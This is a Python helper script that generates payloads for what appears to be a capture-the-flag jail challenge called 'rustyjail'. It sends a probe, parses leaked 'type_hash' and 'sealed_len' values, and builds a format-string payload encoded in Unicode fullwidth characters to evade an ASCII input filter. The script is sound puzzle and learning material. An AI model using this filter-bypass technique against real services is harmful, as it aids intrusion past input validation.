#!/usr/bin/env python3
"""Helper for rustyjail payload generation."""
import re
import sys


def fullwidth(s: str) -> str:
    out = []
    for ch in s:
        code = ord(ch)
        if ch == " ":
            out.append("\u3000")
        elif 0x21 <= code <= 0x7E:
            out.append(chr(code + 0xFEE0))
        else:
            out.append(ch)
    return "".join(out)


def final_payload(type_hash_hex: str, sealed_len: int) -> str:
    h = int(type_hash_hex, 16)
    width = 2048 + (h % 7000)
    ascii_payload = f'fmt(rusty,"{{:+#{width}.{sealed_len}?}}")'
    return fullwidth(ascii_payload)


if __name__ == "__main__":
    if len(sys.argv) == 1:
        print("probe:")
        print(fullwidth('fmt(rusty,"{:+#1.1?}")'))
        print("\nAfter sending the probe, paste the output here and press Ctrl-D.")
        text = sys.stdin.read()
        mh = re.search(r"type_hash: 0x([0-9a-fA-F]+)", text)
        ml = re.search(r"sealed_len: (\d+)", text)
        if not mh or not ml:
            sys.exit("could not find type_hash and sealed_len")
        print("\nfinal:")
        print(final_payload(mh.group(1), int(ml.group(1))))
    elif len(sys.argv) == 3:
        print(final_payload(sys.argv[1], int(sys.argv[2])))
    else:
        print(f"usage: {sys.argv[0]} [type_hash_hex sealed_len]", file=sys.stderr)
        sys.exit(2)
